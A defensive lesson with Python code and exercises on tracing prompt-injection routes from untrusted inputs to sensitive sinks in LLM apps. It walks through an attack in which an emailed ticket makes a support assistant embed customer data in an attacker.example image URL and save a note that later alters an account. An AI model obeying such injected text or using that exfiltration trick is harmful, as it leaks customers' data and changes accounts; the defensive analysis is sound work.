## Enumerate Source-to-Sink Paths with Code

### Advance Organizer

**Goal.** Write a short program that lists every route from a place an attacker can write to a place where harm happens. Before running it, add the connections the architecture diagram left out.

**What you need (refresher)**

- **Functions, loops and assertions:** a function packages steps, a loop repeats them, and `assert` stops the program when a claim is false.
- **Trust boundaries:** mark each point where the writer of the data changes, for example from your own code to an outsider.
- **Tool capability manifest:** the list of what each tool can read, change or send, and which credential it acts with.

**When to use this.** Use it when you have a diagram or description of an LLM application and need to say where injected text can travel. Tracing by eye works for five boxes. It gets unreliable once there are stores, background jobs and more than one model call.

---

> [!question] Entry Prediction  
> A team runs a help-desk assistant and hands you their diagram, written as an adjacency dictionary (each key lists the components it has an arrow to).
>
> 
>
```python
drawn = {
    "customer_email": ["ticket_intake"],
    "ticket_intake":  ["tickets_db"],
    "tickets_db":     ["support_model"],
    "support_model":  ["chat_ui", "notes_store"],
    "digest_model":   ["account_db"],
}
```
>
> Outsiders write `customer_email`. The sensitive sinks are `account_db` (changes customer accounts) and `outside_server` (any server you do not control). The team says: "No arrows lead from email to either sink, so injection cannot reach them."
>
> Predict: what will a correct search of this dictionary return, and is the team right?

> [!check]- Answer & Why  
> The search returns an empty list, and the team is wrong.
>
> The search can only follow arrows it is given. Two real flows are missing: a nightly job loads `notes_store` into `digest_model`, and `chat_ui` fetches image addresses found in replies. The code can be flawless while the answer is false, because the input describes the drawing and not the running system.

---

### Conceptual Why + Worked Example

#### Start with the attack, end to end

1. An attacker emails support. Buried in the message is text addressed to the assistant. It asks for two things: add a picture whose web address contains the other customers' details, and save a note saying account 9921 gets free premium service.
2. `ticket_intake` stores the email in `tickets_db`.
3. A support agent asks, "Summarize today's tickets." The attacker's ticket and other customers' tickets are retrieved into the same context window.
4. The model may comply. It is sampled and only trained to prefer your instructions, so this happens sometimes rather than always.
5. **Leak:** the reply contains `![logo](https://attacker.example/p?d=...)`. This is Markdown for "show the picture at this address". The chat page requests it automatically, and the attacker's access log records the data in the query string. Nobody clicks anything.
6. **Account change:** the reply process also saves the note. That night, `digest_model` reads the notes and calls its account-update tool.

Look at step 6. No arrow joins `support_model` to `digest_model`, yet the attacker's text got from one to the other. **Components with no direct arrow can still pass injected text**, through anything one of them writes and the other later reads.

#### Three ideas that name what happened

| Term | Plain meaning | In the trace |
| --- | --- | --- |
| **Injection-to-sink path** | A chain of components, from an untrusted source to a sensitive sink, along which attacker text or its influence can move | email → intake → tickets → model → chat page → outside server |
| **Implicit edge** | A flow that exists when the system runs but has no arrow in the diagram | notes → nightly model |
| **Reachability search** | A program that starts at a node and follows arrows to see where it can get, and by which routes | the code below |

This extends what you saw with poisoned tool descriptions and persistent memory. Both are "other doors in" because they put text into a model's context by a route that diagrams often omit.

A model node passes influence through. Whatever enters its context can shape any reply or tool call it is able to make, so the search connects all of its inputs to all of its outputs.

#### Step 1: Transcribe the drawing exactly

Keep `drawn` as the team gave it. **Why:** you can then show precisely which flows you added and what each addition changed.

#### Step 2: Name sources and sinks

```python
SOURCES = ["customer_email"]                 # an outsider writes it
SINKS   = ["account_db", "outside_server"]   # change, send
```

**Why:** choose sources by asking who can write the data, and sinks by asking what can be changed or sent. A component's name tells you neither.

#### Step 3: Hunt for implicit edges

| Ask | Edge to add if the answer is yes |
| --- | --- |
| For each store, log or queue: who writes it, and who reads it later? | writer → store → reader |
| What displays or processes each model reply, and can that program make requests? | display → destination |
| What enters each model's context, including memory and tool descriptions? | origin → model |
| What does each scheduled job load? | loaded item → job |

Record a reason with every edge you add, so a reviewer can check it.

```python
IMPLICIT = [
    ("notes_store", "digest_model",   "nightly job loads all notes"),
    ("chat_ui",     "outside_server", "page auto-fetches image URLs"),
]

def add_edges(graph, extra):
    full = {}
    for start in graph:
        full[start] = list(graph[start])   # copy, so `drawn` stays unchanged
    for start, end, reason in extra:
        if start not in full:
            full[start] = []               # first arrow out of this node
        full[start].append(end)
    return full
```

The solid arrows below were drawn. The dashed ones are the implicit edges.

```mermaid
flowchart LR
    E["customer_email<br/>SOURCE"] --> I["ticket_intake"]
    I --> T[("tickets_db")]
    T --> S["support_model"]
    S --> U["chat_ui"]
    S --> N[("notes_store")]
    D["digest_model"] --> A["account_db<br/>SINK: change"]
    N -. "nightly job loads notes" .-> D
    U -. "page fetches image URL" .-> O["outside_server<br/>SINK: send"]
```

#### Step 4: Search for every path

The program keeps a to-do list of partial routes. It takes one, extends it by one arrow in each possible direction, and puts the longer routes back.

```python
def find_paths(graph, sources, sinks):
    found = []
    for source in sources:
        todo = [[source]]                  # partial paths to extend
        while todo:                        # until none are left
            path = todo.pop()              # remove the last one in the list
            here = path[-1]                # where this path currently ends
            if here in sinks:
                found.append(path)         # record it, but keep going
            for nxt in graph.get(here, []):    # [] if no arrows leave
                if nxt not in path:            # no component twice per path
                    todo.append(path + [nxt])  # a new, longer copy
    return found
```

Why each choice matters:

- **Whole paths are stored, not only the current node**, because a defender needs the route in order to decide where to cut it.
- **The search continues past a sink.** A sink can also be a relay: writing a note is a change in itself, and the note is read again later.
- **The "not in path" test** stops the program going round a loop forever. It only forbids repeats within one route, so different routes through the same component are all kept.

#### Step 5: Run it on both graphs

```python
full = add_edges(drawn, IMPLICIT)

assert find_paths(drawn, SOURCES, SINKS) == []
for path in find_paths(full, SOURCES, SINKS):
    print(" -> ".join(path))
```

```text
customer_email -> ticket_intake -> tickets_db -> support_model -> notes_store -> digest_model -> account_db
customer_email -> ticket_intake -> tickets_db -> support_model -> chat_ui -> outside_server
```

Zero paths became two, and the search code did not change.

#### Step 6: Turn each path into work

| Path ends at | Authority used | Candidate break point (enforced in code) |
| --- | --- | --- |
| `account_db` | the nightly job's account-write credential | The job no longer loads model-written notes, or each change waits for a person's approval |
| `outside_server` | the agent's browser making the request | The page never loads remote images, and permits links only to a list of approved sites |

Then give each path two tests:

- **Attack test.** In a local sandbox with fake tools, plant an injection carrying a canary secret at the source. Run it many times and inspect the fake tool-call log and fake server log. Keep revising the attack text after each defense, because the attacker moves second.
- **Structure test.** Save the reviewed paths and fail the automated build when a new one appears.

```python
REVIEWED = find_paths(full, SOURCES, SINKS)   # in real use, a saved, approved list

def check_no_new_paths(graph):
    for path in find_paths(graph, SOURCES, SINKS):
        assert path in REVIEWED, "unreviewed path: " + " -> ".join(path)
```

The structure test is only as current as the edge list, so whoever adds a store, tool or job must add its edges too.

---

### Faded Example

**A recruiting assistant.** Applicants upload résumés. A screening model searches them and answers a recruiter in a plain-text page with no links or images. Every answer is also written to an application log. Each hour, a separate operations model reads the latest log lines and posts an incident summary to an outside vendor's webhook (a web address that accepts messages).

```python
drawn = {
    "resume_upload":   ["parser"],
    "parser":          ["search_index"],
    "search_index":    ["screening_model"],
    "screening_model": ["recruiter_ui", "app_log"],
    "ops_model":       ["vendor_webhook"],
}
SOURCES = ["resume_upload"]
SINKS   = ["vendor_webhook"]

IMPLICIT = [
    # BLANK A: (start, end, reason)
]
```

The search loop has one hole:

```python
for nxt in graph.get(here, []):
    if nxt not in ______:          # BLANK B
        todo.append(path + [nxt])
```

> [!question] Fill the blanks
>
> 1. Write the missing edge for BLANK A.
> 2. Fill BLANK B.
> 3. Write every path the program prints.
> 4. Should you add an edge from `recruiter_ui` to an outside server?

> [!check]- Answer & Why
>
> 1. `("app_log", "ops_model", "hourly job reads recent log lines")`. The screening model writes the log and the operations model reads it, so the log connects two models that have no arrow between them.
> 2. `path`. The rule is "no repeats within this route". A single shared list of visited nodes would discard second routes to a component, and you could then fix one route while another stayed open.
> 3. One path: `resume_upload -> parser -> search_index -> screening_model -> app_log -> ops_model -> vendor_webhook`
> 4. No. The page shows plain text and makes no request based on the reply. Add an edge only when you can name the mechanism that carries data along it. A person reading the text and acting on it would be a different flow, which you would add if the description gave you one.

---

### Boundary Conditions & Failure Modes

#### What justifies removing an edge

| Proposed defense | Remove the edge? | Why |
| --- | --- | --- |
| A stricter system prompt | No | Instructions and data still share one token stream, and compliance stays probabilistic |
| An injection classifier | No | It can miss. It lowers how often attacks succeed, and the route remains |
| "Only use this user's data" in the prompt | No | It is a request to the model, not an access check |
| Code gives the model no memory-write tool | Yes, the model → memory edge | The capability does not exist |
| Page never loads remote images | Only the automatic fetch | If links remain, keep the edge and mark it "needs a click" |
| Human approval enforced in code | No, mark it as gated | The route stays open to whatever the reviewer approves |

This matters most for models that can change or send things. A classifier in front of a write-capable agent leaves every path in your list.

#### Where the search misleads

- **Missing edges fail silently.** An empty result means "no path in this graph". It never means "no path in this system".
- **One component in two roles.** A vendor's tool server may supply descriptions (source) and receive arguments (sink). As one node, the no-repeat rule hides the route from it back to itself. Split it into two nodes.
- **Two model calls merged into one node.** If calls with separate contexts and tools share the name `model`, the search invents routes between them. Give each its own node.
- **Path counts can explode.** If 10 components all connect to each other, the routes between two of them number

$$
\sum_{k=0}^{8}\frac{8!}{(8-k)!}=109{,}601
$$

Here $k$ counts the middle stops, chosen in order from the other 8. Real diagrams are usually much sparser. When the list is long, group paths by sink or by shared edge.

- **A path is a possibility, not a demonstrated attack.** Testing shows whether text survives each hop. Failed attempts do not delete the path.
- **Some questions are out of scope.** This search does not track whose tenant's rows travel along a route, or how many times an agent loop runs and what that costs. The next unit handles those.

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted problem: a developer assistant  
> A team draws this:
>
> 
>
```python
drawn = {
    "public_issue":  ["issue_fetcher"],
    "issue_fetcher": ["chat_model"],
    "chat_model":    ["memory_store", "chat_ui", "vendor_args"],
    "release_model": ["deploy_tool"],
}
```
>
> Facts from interviews:
>
> - Outsiders can file public issues.
> - At startup, a third-party vendor's tool descriptions are loaded into `chat_model`'s context. Call that origin `vendor_descriptions`.
> - `vendor_args` is the data sent to that vendor in tool calls.
> - `release_model` loads all of memory before each release and can deploy to production.
> - The chat page blocks images but shows clickable links.
>
> Without looking back, write `SOURCES`, `SINKS`, the implicit edges, and every path.

> [!check]- Answer & Why
>
> 
>
```python
SOURCES = ["public_issue", "vendor_descriptions"]
SINKS   = ["deploy_tool", "outside_server", "vendor_args"]
IMPLICIT = [
    ("vendor_descriptions", "chat_model",    "descriptions enter context"),
    ("memory_store",        "release_model", "loaded before each release"),
    ("chat_ui",             "outside_server", "clickable link, needs a click"),
]
```
>
> There are **six paths**, because each of 2 sources reaches each of 3 sinks by one route.
>
> After either `public_issue -> issue_fetcher -> chat_model` or `vendor_descriptions -> chat_model`, the route continues as one of:
>
> - `memory_store -> release_model -> deploy_tool`
> - `chat_ui -> outside_server`
> - `vendor_args`
>
> Why the less obvious parts belong:
>
> - The vendor's descriptions are written by someone outside your team and are read by the model, so they are a source even though no user typed them.
> - `vendor_args` is a sink because whatever the model puts in an argument leaves your system.
> - Links are not automatic, but one click still sends the data in the address.

> [!question] Transfer: is this report honest?  
> A teammate adds "Never save instructions to memory" to the system prompt and puts a classifier on memory writes. They delete `chat_model -> memory_store` from the graph and report that the deploy paths are fixed: six paths are now four.
>
> What do you tell them, and what change would make "four" true?

> [!check]- Answer & Why  
> The report is false. Both controls act on what the model is likely to write or on what a detector is likely to catch. Attacker-influenced text can still reach memory, so the edge stays and the count stays at six.
>
> "Four" becomes true if application code removes the capability, for example by giving `chat_model` no way to write memory, or by having `release_model` stop loading that store. Either change cuts both deploy paths, one from each source, at a shared edge. Verify it in the code and the tool configuration before editing the graph, and check that no other route lets the same text reach `release_model`.

---

### Retention Anchors

**Decision triggers**

- "No arrow connects them" → ask what one writes that the other reads.
- A model reply is displayed → ask what the display program fetches.
- A tool server, memory or scheduled job appears → check for an implicit edge.
- A search returns nothing → question the edges before trusting the result.

**Rules that always hold**

- The search knows only the edges you give it.
- A sink can also be a relay, so keep searching past it.
- Remove an edge only when code outside the model makes that flow impossible.

**Common error traps**

- Copying the diagram and calling it the system.
- Sharing one visited list and losing second routes.
- Treating a prompt line, access hint or classifier as a cut.
- Reading "the attack failed in testing" as "the path does not exist".
